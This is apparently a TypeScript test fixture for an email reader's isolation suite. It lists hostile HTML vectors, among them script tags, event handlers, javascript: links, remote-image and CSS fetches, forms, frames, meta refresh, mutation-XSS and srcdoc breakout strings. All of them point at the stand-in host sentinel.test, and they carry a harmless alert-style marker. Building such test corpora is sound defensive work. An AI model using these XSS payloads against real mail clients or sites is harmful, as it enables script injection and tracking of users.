/**
 * Hostile mail corpus for the isolation suite. Each vector tries to run
 * script, reach the network (any host under `sentinel.test`), navigate the
 * top window or open a dialog. The fake API serves these bodies verbatim,
 * either as fragments (as if a broken sanitizer had passed them through) or
 * as complete raw documents. The reader must contain all of them.
 */

export const SENTINEL_HOST = 'sentinel.test';
const S = (sub: string, path = '') => `https://${sub}.${SENTINEL_HOST}/${path}`;
const PWN =
  "try{parent.document.title='PWNED'}catch(e){};try{top.__offtrayPwned=1}catch(e){};try{alert(1)}catch(e){}";

export interface HostileVector {
  key: string;
  subject: string;
  html: string;
}

export const HOSTILE_FRAGMENTS: HostileVector[] = [
  {
    key: 'script',
    subject: 'Script tags',
    html: `<p>Script vectors</p><script>${PWN}</script><script src="${S('js', 'x.js')}"></script><noscript><img src="${S('img', 'noscript.gif')}"></noscript>`,
  },
  {
    key: 'handlers',
    subject: 'Inline event handlers',
    html: `<p onmouseover="${PWN}">Handlers</p><img src="x" onerror="${PWN}"><svg onload="${PWN}"><circle r="4"/></svg><details open ontoggle="${PWN}"><summary>t</summary></details><div tabindex="0" autofocus onfocus="${PWN}">focus</div><body onload="${PWN}"></body>`,
  },
  {
    key: 'jslinks',
    subject: 'javascript: and data: links',
    html: `<p><a id="v-js" href="javascript:${PWN}">javascript link</a></p><p><a id="v-js-entity" href="jav&#x61;script:${PWN}">entity link</a></p><p><a id="v-data" href="data:text/html,<script>alert(1)</script>">data link</a></p><p><a id="v-vb" href="vbscript:msgbox(1)">vbscript link</a></p><svg><a href="javascript:${PWN}"><text x="0" y="12">svg link</text></a></svg>`,
  },
  {
    key: 'images',
    subject: 'Remote images',
    html: `<p>Images</p><img src="${S('img', 'pixel.gif')}" width="1" height="1"><img srcset="${S('img', 'a.png')} 2x"><picture><source srcset="${S('img', 'p.webp')}"><img src="${S('img', 'p.png')}"></picture><img src="${S('img', 'lazy.png')}" loading="lazy"><video poster="${S('img', 'poster.png')}"></video><input type="image" src="${S('img', 'input.png')}"><table background="${S('img', 'table.png')}"><tr><td>t</td></tr></table><svg><image href="${S('img', 'svg.png')}" width="5" height="5"/></svg><audio src="${S('media', 'a.mp3')}" autoplay></audio>`,
  },
  {
    key: 'css',
    subject: 'CSS url() and @import',
    html: `<style>@import url("${S('css', 'import.css')}"); body{background:url("${S('css', 'bg.png')}")} @font-face{font-family:x;src:url(${S('font', 'f.woff')})} p{font-family:x} .c{list-style-image:url(${S('css', 'li.png')})}</style><link rel="stylesheet" href="${S('css', 'link.css')}"><link rel="prefetch" href="${S('prefetch')}"><link rel="preload" as="image" href="${S('preload', 'x.png')}"><div style="background-image:url(${S('css', 'inline.png')})">inline url</div><ul class="c"><li>item</li></ul><p>CSS vectors</p>`,
  },
  {
    key: 'forms',
    subject: 'Forms',
    html: `<form action="${S('form', 'submit')}" method="post"><input name="q" value="secret"><button id="v-submit" type="submit">Submit form</button></form><form action="javascript:${PWN}"><button id="v-submit-js" type="submit">Submit js form</button></form><button id="v-formaction" form="nope" formaction="${S('form', 'fa')}">formaction</button>`,
  },
  {
    key: 'frames',
    subject: 'Nested frames and objects',
    html: `<iframe src="${S('frame')}"></iframe><iframe srcdoc="<script>parent.parent.document.title='PWNED'</script>"></iframe><object data="${S('obj', 'x.bin')}"></object><embed src="${S('embed', 'x')}"><p>Frames</p>`,
  },
  {
    key: 'refresh',
    subject: 'Meta refresh',
    html: `<meta http-equiv="refresh" content="0;url=${S('refresh')}"><meta http-equiv="refresh" content="0;url=javascript:${PWN}"><p>Refresh</p>`,
  },
  {
    key: 'targets',
    subject: 'Links targeting _top and _blank',
    html: `<base href="${S('base')}"><p><a id="v-top" href="${S('nav', 'top')}" target="_top">top link</a></p><p><a id="v-blank" href="${S('nav', 'blank')}" target="_blank">blank link</a></p><p><a id="v-rel" href="/relative">relative link</a></p><p><a id="v-ping" href="${S('nav', 'ping')}" ping="${S('ping')}">ping link</a></p><p><a id="v-self" href="${S('nav', 'self')}">plain link</a></p>`,
  },
  {
    key: 'mxss',
    subject: 'Mutation XSS shapes',
    html: `<math><mtext><table><mglyph><style><img src="${S('img', 'mxss.png')}" onerror="${PWN}"></style></mglyph></table></mtext></math><noscript><p title="</noscript><img src=x onerror=${PWN}>"></p></noscript><p>mXSS</p>`,
  },
];

/** Complete raw documents: head elements, base, refresh, body handlers. */
export const HOSTILE_DOCUMENTS: HostileVector[] = [
  {
    key: 'doc',
    subject: 'Raw document',
    html: `<!doctype html><html><head><meta http-equiv="refresh" content="1;url=${S('refresh', 'doc')}"><meta http-equiv="Content-Security-Policy" content="default-src *"><base href="${S('base')}" target="_top"><script>${PWN}</script><link rel="stylesheet" href="${S('css', 'doc.css')}"><style>@import "${S('css', 'doc-import.css')}";</style></head><body onload="${PWN}" background="${S('img', 'body.png')}"><h1>Raw hostile document</h1><a id="v-doc-link" href="/rel">relative</a><img src="${S('img', 'doc.png')}"><iframe src="${S('frame', 'doc')}"></iframe><form action="${S('form', 'doc')}"><button id="v-doc-submit">go</button></form></body></html>`,
  },
  {
    key: 'doc-escape',
    subject: 'Attempts to break out of srcdoc',
    html: `</body></html><script>${PWN}</script>"'><img src=x onerror="${PWN}"></iframe><script>${PWN}</script><p>escape</p>`,
  },
];

/** Subjects and snippets are text; these must render literally. */
export const HOSTILE_SUBJECT = `<img src="${S('img', 'subject.png')}" onerror="${PWN}">Subject with markup`;
